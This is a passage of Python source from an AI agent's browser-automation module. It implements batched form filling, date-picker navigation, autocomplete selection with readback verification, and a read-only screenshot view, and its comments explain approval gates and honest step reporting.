            # with different repairs, and the one sentence that covered both
            # — "something may be covering it" — was a guess offered on every
            # stuck control, so it taught nothing on the pages where it was
            # right and misdirected on the pages where it was wrong.
            return await shot(
                owner,
                session,
                problem=browse_mod.stuck_reason(
                    stuck.cover, action=action, address=control.address
                ),
                covered=stuck.cover,
            )
        except Exception as exc:  # noqa: BLE001 — a page reason, not a crash
            return await shot(
                owner,
                session,
                problem=(
                    f"could not {action} {control.address!r}: "
                    f"{type(exc).__name__}"
                ),
            )
        try:
            await page.wait_for_load_state("domcontentloaded", timeout=NAV_TIMEOUT_MS)
        except Exception:  # noqa: BLE001 — nothing navigated, which is common
            pass
        await _dismiss_consent(page)
        page = await _adopt_new_tab(owner, key, page, before)
        # An action is exactly the moment a page is most likely to be BUSY
        # rather than finished — this is the read that lands on the results
        # page a search is still fetching.
        snapshot = await shot(
            owner,
            session,
            notice=pressed.note,
            started_work=True,
            covered=pressed.cover,
        )
        # What was ACTUALLY pressed, off the live-resolved control — the fact
        # the trace could not state (the Ananasowa mis-press logged as a clean
        # `target=press:c17·…` success). Only here, on a real press.
        snapshot.pressed = browse_mod.pressed_record(control)
        if expect_download and not snapshot.downloads:
            # Said HERE rather than at the gate, because it is only true here:
            # the press that works says nothing, and the press that produced no
            # file is the only one that needs the sentence (#271).
            snapshot.notice = (
                f"{snapshot.notice} {browse_mod.NO_FILE_YET}".strip()
            )
        return snapshot

    return _submit(job, timeout)


def browse_fill(
    steps: list[dict],
    *,
    mutating: bool = False,
    topic: str = "",
    expect_epoch: int | None = None,
    key: str = "",
    timeout: float = 240.0,
) -> browse_mod.Snapshot:
    """Fill in a form — several controls, then at most one press — as ONE act.

    A person searching for a flight sets origin, destination, both dates,
    passengers and cabin, then presses search. Doing that one call at a time
    cost the model six round trips and the owner six echo lines, and on a form
    where every field is a combobox it did not finish at all.

    **`fill` is the compound verb, and it is the reason this exists.** On these
    forms a destination box is not a text field: typing opens a list that did
    not exist when the batch was composed, so the model CANNOT name the option
    it will need. `fill` types, waits for the page to answer, and presses the
    option that matches — using the same ladder as `choose`, and only ever
    pressing something the page opened IN RESPONSE (`option`), never a control
    that merely happened to appear.

    **It stops at the first step it cannot carry out, and never skips one.**
    Order on these pages is a dependency statement, so "did 7, skipped 3, did
    the rest" is unreviewable against the card the owner approved — and the
    approved press is made only if every step before it verified. A batch that
    could not establish its values ends UNSENT, saying so."""
    reason = unavailable_reason()
    if reason:
        raise BrowserUnavailable(reason)

    async def job(owner: _Owner) -> browse_mod.Snapshot:
        act_began = time.perf_counter()   # see browse_act
        session = await _session(owner, key, opening=False)
        page = session.page
        # Before anything is read or pressed, and INSIDE the owner loop: the
        # gate ran in the caller's thread, and another chat can navigate this
        # page in the gap between the card and here.
        if expect_epoch is not None and session.epoch != expect_epoch:
            raise BrowserUnavailable(PAGE_TAKEN)
        session.handoff_resumed_epoch = None
        ledger: list[str] = []
        dated = False   # a day cell was pressed: see `_stop`
        last = len(steps) - 1
        started_at = str(page.url or "")
        for index, step in enumerate(steps):
            asked = str(step.get("target", "") or "")
            verb = str(step.get("do") or step.get("action") or browse_mod.FILL).lower()
            value = str(step.get("value", "") or step.get("text", "") or "")
            # Narrowed the same way the listing the model read was — see
            # browse_act, same reasoning, and each step names its own control.
            # Same digits guard too: a numeric step target may resolve by
            # number but never reorder the list it resolves against.
            raw, *_ = await _enumerate(page, topic or browse_mod.act_needle(asked))
            live = browse_mod.controls_from(raw)
            found = browse_mod.resolve(live, asked)
            control = found.control
            if control is None:
                return await _stop(
                    owner, session, ledger, index, len(steps),
                    f"{found.problem}", dated=dated, act_began=act_began,
                )
            if control.kind == browse_mod.PASSWORD:
                return await _stop(
                    owner, session, ledger, index, len(steps),
                    "it is a password field, and aish never types passwords",
                    dated=dated, act_began=act_began,
                )
            if control.mutating and not (index == last and mutating):
                return await _stop(
                    owner, session, ledger, index, len(steps),
                    f"{control.address!r} needs approval of its own and this "
                    "batch was not approved for it — the page changed under it",
                    dated=dated, act_began=act_began,
                )
            session.epoch += 1
            try:
                said = await _run_step(page, control, verb, value, live, session)
            except _StepFailed as exc:
                return await _stop(
                    owner, session, ledger, index, len(steps), str(exc),
                    dated=dated, act_began=act_began,
                )
            except Stuck as stuck:
                # A consent wall rendering mid-batch is a case this file
                # already names, so the batch gets the same account of it a
                # single action does (#321) — otherwise a covered control
                # arrives here as a bare `Exception` with an empty message.
                return await _stop(
                    owner, session, ledger, index, len(steps),
                    browse_mod.stuck_reason(
                        stuck.cover, action=verb, address=control.address
                    ),
                    dated=dated, act_began=act_began, covered=stuck.cover,
                )
            except Exception as exc:  # noqa: BLE001 — a page reason, not a crash
                return await _stop(
                    owner, session, ledger, index, len(steps),
                    f"could not {verb} it ({type(exc).__name__}: {exc})",
                    dated=dated, act_began=act_began,
                )
            ledger.append(f"{index + 1}. {said}")
            dated = dated or verb == "date"
            try:
                await page.wait_for_load_state("domcontentloaded", timeout=NAV_TIMEOUT_MS)
            except Exception:  # noqa: BLE001 — nothing navigated, which is common
                pass
            if str(page.url or "") != started_at and index != last:
                # The remaining steps were composed against a document that no
                # longer exists. The delta machinery sends the whole page on a
                # URL change, which is the right reply to standing somewhere new.
                return await _stop(
                    owner, session, ledger, index + 1, len(steps),
                    "the page navigated, so the rest of the batch was composed "
                    "against a page you are no longer on",
                    after=True, dated=dated, act_began=act_began,
                )
        # The last step of a form-fill is usually the press that sends it, so
        # this is the read that lands on a results page still being fetched.
        act_ms = round((time.perf_counter() - act_began) * 1000)
        snapshot = await _snapshot(owner, session, match=topic, started_work=True)
        snapshot.phases["act_ms"] = act_ms   # the steps, not the closing read
        snapshot.phases["steps"] = len(steps)
        snapshot.ledger = ledger
        return snapshot

    return _submit(job, timeout)


async def _read_calendar(page: Any, n: int) -> dict:
    """The open picker, as the page describes it — or {"found": False}."""
    try:
        return await page.evaluate(browse_mod.CALENDAR_JS, {"n": int(n)}) or {}
    except Exception:  # noqa: BLE001 — a page that will not answer has no picker
        return {}


def _cells_of(grid: dict) -> list:
    return [
        browse_mod.Cell(
            tag=int(raw.get("tag", 0)),
            text=str(raw.get("text") or ""),
            label=str(raw.get("label") or ""),
            stamp=str(raw.get("stamp") or ""),
            disabled=bool(raw.get("disabled")),
            onscreen=bool(raw.get("onscreen")),
        )
        for raw in (grid.get("cells") or [])
    ]


def _grid_signature(grid: dict) -> tuple:
    """Enough of a picker to tell whether pressing an arrow changed it."""
    return (
        str(grid.get("heading") or ""),
        tuple(sorted((c.get("label") or c.get("text") or "") for c in grid.get("cells") or [])),
    )


async def _press_in_picker(page: Any, tag: int) -> None:
    target = page.locator(f'[data-aish-cell="{int(tag)}"]').first
    await _centre(target)
    await _press(page, target, mutating=False, href="")


# How many of a picker's own controls a refusal names. Enough to identify the
# widget's shape, bounded because the refusal is read by a model that then has
# to do something else.
_ARROWS_NAMED = 6


async def _pick_date(page: Any, control: Any, value: str, before: list) -> str:
    """Set a date by pressing the day in the picker the field opens.

    **The cells are pressed sight-unseen, so the fence has to be narrow.** A
    date step may press only what is INSIDE the grid its own field opened, only
    a cell matching the date the owner's step named, plus that picker's own
    month arrows — and never anything that submits. A calendar sits inside the
    search form on most booking sites, and a `<button>` with no type attribute
    IS a submit button, so a next-month arrow can be a form submit nobody
    approved.

    Everything about the walk is a heuristic; nothing about the RESULT is. The
    field is read back afterwards, and a value that cannot be confirmed says so
    rather than being reported as done."""
    wanted = browse_mod.read_date(value)
    if wanted is None or not wanted.month:
        raise _StepFailed(
            f"{value!r} is not a date aish can read — give it as 2026-09-07"
        )
    grid = await _read_calendar(page, control.n)
    if not grid.get("found"):
        # Not open yet: pressing the field is what opens it. A range picker
        # that is ALREADY open must not be pressed again — that closes it, and
        # on most range widgets it resets the half-made selection.
        target, _top = await _find(page, control.n)
        if target is None:
            raise _StepFailed(f"{control.address!r} left the page mid-batch")
        await _centre(target)
        await _press(page, target, mutating=False, href="")
        await _settle(page)
        grid = await _read_calendar(page, control.n)
    if not (grid.get("cells") or []) and control.kind == browse_mod.FIELD:
        # NOT every date field is a picker. intercity.pl's asks for the date in
        # words — "podaj datę w formacie cztery cyfry roku - dwie cyfry
        # miesiąca…" — and is an ordinary text box: pressing it opens nothing,
        # and refusing was aish declining to do the easiest thing on the page.
        # Typed as ISO, then read back like any other value. The test is NO
        # DAY CELLS rather than no container: on intercity the field's own
        # wrapper matches a picker-ish selector, so "a grid was found" is true
        # and empty.
        box, _top = await _find(page, control.n)
        if box is None:
            raise _StepFailed(f"{control.address!r} left the page mid-batch")
        await _type(page, box, text=value, submit=False)
        await _settle(page)
        raw, *_ = await _enumerate(page)
        said = _readback(
            browse_mod.controls_from(raw), control, value, kind="typed"
        )
        return f"{said} (no picker opened; typed the date instead)"
    if not grid.get("found"):
        raise _StepFailed(
            f"pressing {control.address!r} opened no date picker aish can read"
        )

    hops = 0
    seen: set = set()
    while True:
        cells = _cells_of(grid)
        heading = str(grid.get("heading") or "")
        # What THIS PAGE calls its months, asked of the browser in the page's
        # own locale. Re-read every hop because a picker may re-render, and a
        # table read once from a widget that has since been replaced is the
        # same class of stale as a tag read once.
        months = browse_mod.month_table(grid.get("months") or {})
        pick = browse_mod.pick_day(cells, wanted, heading, months)
        if pick.tag is not None:
            await _press_in_picker(page, pick.tag)
            await _settle(page)
            raw, *_ = await _enumerate(page)
            said = _readback(
                browse_mod.controls_from(raw), control, value, kind="picked"
            )
            walked = f", after walking {hops} month(s)" if hops else ""
            return f"{said} (pressed {pick.label or wanted.day!r}{walked})"
        if "not in the month" not in pick.problem:
            raise _StepFailed(f"{control.address!r}: {pick.problem}")
        # The heading first; failing that, the span the CELLS themselves state.
        on_show = browse_mod.months_on_show(cells, heading, months)
        if not on_show:
            raise _StepFailed(
                f"{control.address!r}: that date is not on the picker's open "
                "month, and the picker does not say which month it is showing, "
                "so aish will not walk it blind"
            )
        want = (wanted.year or on_show[-1][0], wanted.month)
        forward = on_show[-1] < want
        if not forward and want > on_show[0]:
            # Inside the span already and still not found: the day is simply
            # not offered (a sold-out date, a past date), and walking would
            # leave the month that DOES contain it.
            raise _StepFailed(
                f"{control.address!r}: {value!r} is on a month the picker is "
                "already showing, but that day cannot be chosen on this page"
            )
        shown_year, shown_month = on_show[0] if not forward else on_show[-1]
        nav = list(grid.get("nav") or [])
        arrow = browse_mod.choose_arrow(
            nav, on_show, forward=forward, months=months
        )
        if arrow is None:
            # NAME what was rejected. "aish cannot find its next-month arrow"
            # is a dead end for the model and was a dead end for the person
            # diagnosing it: the cells are deliberately not in the page's
            # control list, so a date step that refuses here leaves no second
            # way to press a day, and the one fact that would explain it — what
            # the picker's own controls are actually CALLED — was computed here
            # and thrown away. On lot.com they were called 'October 2026'.
            saw = ", ".join(
                repr(str(one.get("name") or "")) for one in nav[:_ARROWS_NAMED]
            ) or "nothing that could move it"
            more = f" (+{len(nav) - _ARROWS_NAMED} more)" if len(nav) > _ARROWS_NAMED else ""
            raise _StepFailed(
                f"{control.address!r}: the picker is showing "
                f"{heading or 'another month'} and aish cannot find its "
                f"{'next' if forward else 'previous'}-month arrow. Its own "
                f"controls are: {saw}{more}"
            )
        if arrow.get("submits"):
            raise _StepFailed(
                f"{control.address!r}: this picker's "
                f"{'next' if forward else 'previous'}-month control "
                f"({str(arrow.get('name'))!r}) is a form submit button, so "
                "pressing it could send the form. Move the month yourself"
            )
        hops += 1
        if hops > browse_mod.MONTH_HOPS:
            raise _StepFailed(
                f"{control.address!r}: walked {browse_mod.MONTH_HOPS} months "
                "without reaching that date"
            )
        signature = _grid_signature(grid)
        if signature in seen:
            raise _StepFailed(
                f"{control.address!r}: the picker stopped changing at "
                f"{heading or 'this month'} — it does not go that far"
            )
        seen.add(signature)
        await _press_in_picker(page, int(arrow["tag"]))
        await _settle(page)
        grid = await _read_calendar(page, control.n)
        if not grid.get("found"):
            raise _StepFailed(
                f"{control.address!r}: the picker closed while moving months"
            )


class _StepFailed(Exception):
    """A batch step the page would not take. Carries what to tell the model."""


async def _run_step(
    page: Any, control: Any, verb: str, value: str, before: list, session: Any = None
) -> str:
    """Carry out one step and say what the control HOLDS afterwards."""
    if verb == "date":
        # It finds and opens its own widget, and must NOT re-press a field
        # whose picker is already standing open.
        return await _pick_date(page, control, value, before)
    target, _top = await _find(page, control.n)
    if target is None:
        raise _StepFailed(f"{control.address!r} left the page mid-batch")
    gone = await _reachable_now(target)
    if gone:
        raise _StepFailed(f"{control.address!r} cannot be pressed now ({gone})")
    await _centre(target)
    if verb == "choose":
        await _choose(target, value)
        return f"{control.address!r} ← {value!r} (from its list)"
    if verb in ("click", "check"):
        # The note travels. `_press` escalates below a real click and `_took`
        # says whether the page took it — and a batch used to DROP that, so the
        # same disabled 'Potwierdź' reported "the click would not land … aish
        # could not check whether the page took it" through `browse_act` and a
        # flat "pressed 'Potwierdź'" inside a fill. The model believed the
        # batch, said the dates were set, and they were not. A batch must never
        # be more confident than the single act it is made of.
        pressed = await _press(
            page, target, mutating=control.mutating, href="",
            enter_first=control.focus_row,
        )
        said = f"pressed {control.address!r}"
        return f"{said} — {pressed.note}" if pressed.note else said
    await _type(page, target, text=value, submit=False)
    return await _commit_suggestion(page, control, value, before, session)


async def _picker_standing_open(page: Any, controls: list, control: Any) -> bool:
    """Is this field's own date picker open over it, right now? (#348)

    Two things this gets right that the obvious version does not, both of them
    already paid for elsewhere in this file:

    **It tests CELLS, not `found`.** `CALENDAR_JS` falls back to a document-wide
    search for picker-ish class names, so on intercity.pl a plain text date box
    matches its own wrapper and "a grid was found" is true and empty —
    `_pick_date` says exactly this and tests the cells for exactly this reason.
    Testing `found` would put *its date picker is still open* on any field
    sitting anywhere near a `[class*=datepicker]`, which is a NEW false sentence
    in aish's own voice, on more pages than the one this change removes.

    **It re-resolves by ADDRESS.** `n` is assignment order and a narrowed
    enumeration emits the matched control FIRST, so a control resolved from a
    narrowed pass carries a number that a later unnarrowed pass has since given
    to something else — on lot.com, n=0 went from 'Lot do:' to 'Zamknij pasek
    informacyjny'. The address survives both passes; the number does not.

    Only a field is asked, because only a field has a picker to stand open over
    it, and this costs a whole-document walk."""
    if getattr(control, "kind", "") != browse_mod.FIELD:
        return False
    live = next(
        (c for c in controls if c.address == control.address), None
    )
    if live is None:
        return False
    grid = await _read_calendar(page, live.n)
    return bool(grid.get("cells") or [])


async def _commit_suggestion(
    page: Any, control: Any, value: str, before: list, session: Any = None
) -> str:
    """Typing is not choosing. If the page answered with a list, press the
    entry that matches; if it did not, the text stands on its own.

    **What counts as an entry, and why it is no longer `role=option` alone
    (#348).** The candidate set used to be controls the page marked
    `role=option` or `role=treeitem`. On lot.com the destination suggestion is
    a plain `<button>`, so `fill` could not commit a destination there whatever
    string was typed — it typed, found nothing it recognised as an option, and
    reported the text back as though the field were an ordinary one. That cost
    three round trips per airport field, and it read like a matching failure
    when it was a kind failure: on 2026-09-01 the ledger said `'Lot do:' ←
    'NRT'` and the model, correctly not trusting that, pressed the suggestion
    itself on the next call.

    So a candidate is now anything the page put there IN RESPONSE — which is
    the fence that was always doing the work, and it is unchanged: `address not
    in was` means this control did not exist before the keystrokes. What
    changes is that a page no longer has to have declared the ARIA role for its
    own list to be usable.

    Three things keep that safe, and they are stricter than what they replace:

    - a candidate the page did not declare an option is matched with `strict=`,
      so only a WHOLE label matches — the substring rung is exactly where an
      undeclared candidate set could pick the wrong neighbour;
    - a candidate that SUBMITS the form is refused outright. A form-fill has
      not finished composing when this runs, and pressing a submit here would
      send it — the one irreversible thing on the page, reached by a rung that
      exists to choose a word;
    - a candidate needing its own approval is refused, as before.

    Anything ambiguous still raises rather than guessing."""
    # The list is fetched, not rendered locally, so reading straight after the
    # keystrokes reads the page BEFORE it answered — and "no suggestions
    # appeared" would then be a race reported as a fact. Snapshots have always
    # settled; a batch's intermediate reads did not, which is precisely where
    # the readback this design rests on would have been raced.
    #
    # `inflight` is what closes the rest of that race (#348). A debounced
    # autocomplete has not even ISSUED its request 350ms after the keystrokes,
    # and once it has, a request on the wire is invisible to the quiet clock —
    # so the short bar could be met while the answer was still coming. It can
    # only lengthen this wait; see `_settle`.
    await _settle(
        page, inflight=(lambda: session.inflight) if session is not None else None
    )
    raw, *_ = await _enumerate(page)
    after = browse_mod.controls_from(raw)
    was = {c.address for c in before}
    appeared = [c for c in after if c.address not in was]
    # TWO STAGES, not one preference (#348). The first version read
    # `[options] or [everything else]`, which meant a page rendering ANY
    # declared option shadowed the undeclared rung entirely — and that is
    # precisely lot.com, whose destination panel renders two static options
    # ('Dowolny kierunek', 'Siatka połączeń') beside the real suggestion drawn
    # as a button. The widening would have bought nothing on the site it was
    # written for.
    #
    # So: try the DECLARED list on its own terms first, with the substring rung
    # intact, exactly as before this change. Only if nothing there matches does
    # the undeclared rung run, and it runs strictly. Existing pages keep their
    # behaviour to the letter; the new rung can only ever add a commit that
    # could not happen before.
    declared_now = [c for c in appeared if c.option]
    undeclared = [c for c in appeared if not c.option and not c.submits]
    offered = declared_now
    if not offered:
        offered = undeclared
    if not offered:
        # Nothing was offered, so the typed text is the whole result — which is
        # exactly the case where a picker standing open over the field means
        # the ledger's `←` would claim more than was checked. Asked of
        # `CALENDAR_JS`, the code that already knows how to find a field's own
        # widget, rather than of the ARIA roles: a picker that declares itself
        # a dialog and one that does not are the same fact here.
        return _readback(
            after, control, value,
            picker_open=await _picker_standing_open(page, after, control),
        )
    declared = bool(offered) and all(c.option for c in offered)
    picked = browse_mod.match_option(
        [(c.name, c.address) for c in offered], value, strict=not declared
    )
    if picked.problem and declared and undeclared:
        # The page's own list did not have it. Before giving up, the controls
        # it drew WITHOUT declaring them are still things it put there in
        # response to the typing — and on lot.com that is where the answer is.
        second = browse_mod.match_option(
            [(c.name, c.address) for c in undeclared], value, strict=True
        )
        if not second.problem:
            picked, declared, offered = second, False, undeclared
    if picked.problem:
        if not declared:
            # **A miss against UNDECLARED candidates is not a failure**, and
            # getting this wrong would break fills that work today. When the
            # page marked its list `role=option` it SAID these are the choices,
            # so not matching one is a real problem and the model needs to hear
            # it. When it did not, the only thing observed is that something
            # appeared after the typing — a clear ✕ inside the field, a
            # validation hint, a spinner that became a button — and "none of
            # those was a suggestion" is the ordinary case, not an error.
            #
            # Before this widening those controls were never candidates at all
            # and the step fell through to the readback. It still does. The
            # widening may only ever ADD a commit that could not happen before;
            # it must never turn a step that worked into a stopped batch.
            return _readback(
                after, control, value,
                picker_open=await _picker_standing_open(page, after, control),
            )
        raise _StepFailed(
            f"{control.address!r} offered {len(offered)} suggestions and "
            f"{picked.problem} Nothing was chosen"
        )
    chosen = next(c for c in after if c.address == picked.value)
    if chosen.mutating:
        raise _StepFailed(
            f"the suggestion {chosen.address!r} needs approval of its own, so "
            "it was not pressed"
        )
    if chosen.submits:
        # Belt and braces: `offered` already excluded these. Kept because the
        # cost of the two disagreeing is a form sent mid-compose.
        raise _StepFailed(
            f"the suggestion {chosen.address!r} would SEND this form, and a "
            "form being filled is not finished. Nothing was pressed"
        )
    element, _top = await _find(page, chosen.n)
    if element is None:
        raise _StepFailed(f"the suggestion {chosen.address!r} vanished before it could be pressed")
    await _centre(element)
    await _press(page, element, mutating=False, href="")
    await _settle(page)
    raw, *_ = await _enumerate(page)
    said = _readback(
        browse_mod.controls_from(raw), control, picked.label, kind="picked"
    )
    return f"{said} (picked {picked.label!r} from {len(offered)} suggestions)"


def _held(controls: list, address: str) -> str | None:
    """What the control actually holds now — read back, never assumed.

    None means UNREADABLE, which is a third outcome and not a synonym for
    empty: only a `field` carries `currently:`, and a great many date and
    passenger "fields" on booking sites are a button or a div showing text. A
    caller that folds None into the asked value states a value nobody verified,
    in aish's own voice, above the untrusted banner."""
    for control in controls:
        if control.address == address:
            if control.detail.startswith("currently: "):
                return control.detail[len("currently: "):]
            return None
    return None


def _readback(
    controls: list, control: Any, value: str, *, kind: str = "typed",
    picker_open: bool = False,
) -> str:
    """One ledger line, saying whether the value was VERIFIED or merely done.

    The distinction is the point: "the field holds X" and "aish did X and the
    control says nothing back" are different claims, and only the first is
    evidence. Collapsing them is how a ledger states a value nobody checked.

    **`picker_open` is a THIRD claim this had no way to make (#348).** A
    readback proves what the INPUT holds. It proves nothing about what the FORM
    has taken, and on a field with a picker standing open over it those two
    routinely disagree — the box shows the typed text while the widget has
    accepted nothing. On 2026-09-01 this line read `'Wybierz datę…' ←
    '19-03-2027'` with lot.com's picker open and its *Potwierdź* button
    DISABLED; the model reasonably read a verified value, said the dates were
    set, and then spent three calls discovering they were not.

    So where a picker is open the line says what was seen and what was NOT
    checked, in aish's own voice, and stops there. It does not diagnose — "the
    page rejected it" would be a guess, and a picker open over a field that has
    in fact taken the value is an ordinary thing for a page to do."""
    held = _held(controls, control.address)
    unchecked = (
        " — its date picker is still open, and whether the form has taken this "
        "is not something aish checked"
        if picker_open
        else ""
    )
    if held:
        return f"{control.address!r} ← {held!r}{unchecked}"
    return (
        f"{control.address!r} ← {value!r} ({kind}; the control shows nothing "
        f"readable back){unchecked}"
    )


async def _stop(
    owner: _Owner,
    session: _Session,
    ledger: list[str],
    done: int,
    total: int,
    why: str,
    *,
    after: bool = False,
    dated: bool = False,
    covered: browse_mod.Cover | None = None,
    act_began: float | None = None,
) -> browse_mod.Snapshot:
    """End a batch part-way and say exactly where it got to.

    The unspent approval is stated out loud: a card said "send this form", and
    if that press was never made the model must not report the form as sent —
    nor may the next batch inherit the yes."""
    step = done + (0 if after else 1)
    ledger = list(ledger)
    ledger.append(f"{step}. STOPPED: {why}")
    if step < total:
        ledger.append(
            f"steps {step + 1}–{total} were not attempted, and any approved "
            "press in them was NOT made"
        )
    if dated:
        # Re-running a fill is one fill; re-running a DATE is not. A range
        # picker takes the first press as the start and the second as the end,
        # so a retry composed as though nothing had happened silently sets the
        # wrong half of somebody's trip.
        ledger.append(
            "a date was already set before this stopped, so the picker may be "
            "holding half a range — check what the date fields hold before "
            "setting them again, and clear them if they are wrong"
        )
    session.epoch += 1
    # BEFORE the snapshot, so `act_ms` is the steps that ran and nothing else —
    # the same rule and the same arithmetic as `browse_act` and `browse_fill`.
    # Subtracting the snapshot's phases back out afterwards was a second method
    # for one fact, keyed on phase NAMES, so a rename would have silently
    # restored the overlap it existed to remove.
    act_ms = (
        round((time.perf_counter() - act_began) * 1000)
        if act_began is not None
        else 0
    )
    snapshot = await _snapshot(
        owner,
        session,
        problem=(
            f"the batch stopped at step {step} of {total} — {why}. Here is the "
            "page as it is now; carry on from what the steps below report."
        ),
        covered=covered,
    )
    snapshot.ledger = ledger
    # A batch that STOPPED is the one whose timings matter most — it is where a
    # form-fill spends its seconds and then has nothing to show for them — and
    # the completed path stamps these after `_snapshot` returns, which this path
    # never reaches (#348). Without it `act_ms` would be absent exactly on the
    # slow failures.
    if act_began is not None:
        snapshot.phases["act_ms"] = act_ms
        snapshot.phases["steps"] = total
        snapshot.phases["stopped_at"] = done
    return snapshot


# --------------------------------------------- watching a chat's own tab (#289)
#
# A window onto the page the MODEL is driving, for an owner who otherwise has
# no way to see it. Read-only, and deliberately NOT the remote view.
#
# **It is not the remote view because it cannot be.** `_open_view` tears the
# whole read context down and relaunches it view-shaped: a fixed viewport and
# `device_scale_factor` are LAUNCH arguments on a persistent context, and Chrome
# locks the profile directory, so there is no way to point the existing sheet at
# a browse tab. `close_now()` empties `browse_pages`, so opening `/browser`
# destroys every chat's page. Watch mode must never do that — it is a window
# onto a tab that already exists, so it photographs that tab where it stands.
#
# **What it does to the page, in full: it takes a screenshot, and it reads the
# address, the title, and whether the tab is still open.** Nothing else, and
# `TestWatchingTheTabTheModelIsDriving` pins that as a LIST rather than as an
# intention — its fake page raises on every other attribute, so a verb this
# ever grows fails there first. No resize, no scroll, no click, no
# keyboard, and nothing injected — not even the activity probe `_WATCH_JS`
# installs for the remote view, which is why this polls on a plain interval
# rather than reusing `watch_step`. The reason is semantic and must not be
# "improved" on: every gate decision downstream is made against the page as the
# MODEL was shown it, so a human scrolling changes the reachable set and a
# resize crosses a responsive breakpoint and renames controls. The act-time
# fence would then correctly refuse each act, and the flow becomes a refusal
# storm that reads as the model flailing. Temporal separation is the only fix,
# and stepping in is a later slice with its own approval.
#
# **A picture is a VIEW, never a control.** Nothing in the browse gate, the
# act-time fence, the irreversible refusals or the host grant may be relaxed,
# widened or checked less carefully because the owner can now watch — #295 P2
# is explicit that "he will see it" is not a safety argument, and this is
# exactly the place someone would be tempted to make it.
#
# **Nothing is stored.** `_evidence_frame` writes one file per snapshot into a
# store with its own cap (#318); a watch stream at one frame a second would
# turn that store over in minutes. These bytes go to the socket and nowhere
# else — no `media.store` call exists on this path.
#
# **And it never keeps a tab alive.** `session.touched` is deliberately not
# updated here: watching consents to nothing and changes nothing, including how
# long the reaper leaves the page open.

# Why a picture is not being sent. A closed vocabulary because the client turns
# each one into a different sentence, and they route to different repairs.
WATCH_NO_BROWSER = "browser-off"   # disabled, or unavailable on preview
WATCH_HANDS = "hands"              # the owner's own /browser view has the browser
WATCH_NO_PAGE = "no-page"          # this chat is not on a page right now
WATCH_FAILED = "failed"            # the capture did not come back


@dataclass
class WatchFrame:
    """One live look at the page a chat is driving. Never stored, never logged.

    Deliberately carries no width/height: the remote view needs those to map a
    tap into page coordinates, and there is no tap here. Not carrying them is
    the cheapest possible statement that nothing on this path can address a
    point on the page."""

    jpeg: bytes
    url: str
    title: str


def browse_watch_frame(
    key: str = "", *, timeout: float = 20.0
) -> tuple[WatchFrame | None, str]:
    """(a picture of this chat's tab, or the reason there is none).

    **The one refusal that is a safety property is the first branch:** never
    while the owner's own hands are on the browser. `/browser` outranks watch
    mode — it takes the whole context — and while `owner.view` is set there is
    nothing of the model's left to photograph anyway. Written here, at the
    capture, so it is one line rather than an ordering the callers have to keep.

    A watcher NEVER launches Chrome. A poll that started the thing it polls
    would bring a browser up on a machine nobody asked, which is the same rule
    `_no_browser_yet` already keeps for the remote view's probe."""
    if unavailable_reason():
        return None, WATCH_NO_BROWSER
    if _no_browser_yet():
        return None, WATCH_NO_PAGE

    async def job(owner: _Owner) -> tuple[WatchFrame | None, str]:
        if owner.view is not None:
            return None, WATCH_HANDS
        session = owner.browse_pages.get(key)
        if session is None:
            return None, WATCH_NO_PAGE
        page = session.page
        try:
            if page.is_closed():
                return None, WATCH_NO_PAGE
        except Exception:  # noqa: BLE001 — a page that cannot answer is gone
            return None, WATCH_NO_PAGE
        jpeg = await page.screenshot(
            type="jpeg", quality=FRAME_JPEG_QUALITY, timeout=FRAME_TIMEOUT_MS
        )
        return (
            WatchFrame(
                jpeg=bytes(jpeg),
                url=str(page.url or ""),
                title=str(await page.title() or ""),
            ),
            "",
        )

    try:
        return _submit(job, timeout)
    except Exception:  # noqa: BLE001 — a look that failed is a look that failed
        return None, WATCH_FAILED


def browse_tab_count() -> int:
    """How many chats hold a browse tab right now.

    Only ever used to SAY WHAT IS ABOUT TO BE CLOSED: opening `/browser` tears
    the context down and takes every one of these with it, and doing that
    silently is the thing #289 asks it not to do. Never launches Chrome to
    answer — with no browser running there is nothing to close."""
    if _no_browser_yet():
        return 0

    async def job(owner: _Owner) -> int:
        alive = 0
        for session in owner.browse_pages.values():
            try:
                if not session.page.is_closed():
                    alive += 1
            except Exception:  # noqa: BLE001 — a page that cannot answer is gone
                continue
        return alive

    try:
        return int(_submit(job, 10.0))
    except Exception:  # noqa: BLE001 — a count that cannot be taken claims nothing
        return 0


def browse_fields(*, key: str = "", timeout: float = 20.0) -> list:
    """The controls on the live page, without the page — for a card that has to
    say what a form currently HOLDS.

    Deliberately a fresh read rather than the snapshot the gate already has.
    The whole reason the card needs this is that filling needs no approval, so
    values are set in one call and submitted in another, and a page is free to
    reset a date in the gap; a card drawn from the last picture would show
    exactly the stale values it exists to catch. No text, no settle — this is
    an enumeration and nothing else, because it runs inside the gate with the
    owner waiting.

    Returns [] rather than raising: a card that cannot read the form is worse
    without its button than with it, so the caller falls back to what it knows
    and says which it is showing."""
    if unavailable_reason():
        return []

    async def job(owner: _Owner) -> list:
        session = await _session(owner, key, opening=False)
        raw, *_ = await _enumerate(session.page)
        return browse_mod.controls_from(raw)

    try:
        return _submit(job, timeout)
    except Exception:  # noqa: BLE001 — no page, no session, a torn-down browser
        return []


def browse_close(key: str = "") -> None:
    """End ONE CHAT's session. The context and the profile stay."""

    async def job(owner: _Owner) -> None:
        await _drop(owner, key)

    with contextlib.suppress(Exception):
        _submit(job, 30.0)


def browse_pause(
    key: str,
    *,
    reason: str = "",
    expect_epoch: int | None = None,
    timeout: float = 15.0,
) -> str:
    """Pin an active browse session across idle timeouts while waiting for 2FA/CAPTCHA handoff."""
    if _no_browser_yet():
        return ""

    async def job(owner: _Owner) -> str:
        if owner.view is not None:
            raise BrowserUnavailable(DRIVEN_BY_HAND)
        session = owner.browse_pages.get(key)
        if session is None:
            return ""
        try:
            if session.page.is_closed():
                return ""
        except Exception:  # noqa: BLE001
            return ""
        if expect_epoch is not None and session.epoch != expect_epoch:
            if not (
                session.handoff_resumed_epoch is not None
                and expect_epoch == session.handoff_resumed_epoch
            ):
                raise BrowserUnavailable(PAGE_TAKEN)
        now = time.monotonic()
        session.paused_for_view = True
        session.paused_at = now
        session.pause_reason = reason or "awaiting owner handoff"
        session.touched = now
        return str(session.page.url or "") or "about:blank"

    return str(_submit(job, timeout) or "")


def view_close() -> list[str]:
    """End the view. Returns the hosts it watched a sign-in happen at.

    Nothing is ASKED any more, and that is the change. Whether he is signed in
    stopped being a fact anybody asserts the moment aish started reading it off
    the page: a page that has stopped asking for a password, after one went in,
    is a sign-in — observed, not claimed. Three versions of the question were
    wrong before this (inferred from a visit, inferred from a close, and then
    offered as the whole browsing history under one batch yes), and the fourth
    version of a question nobody can answer reliably is not the fix.

    The list comes back only so the caller can say what it saw."""

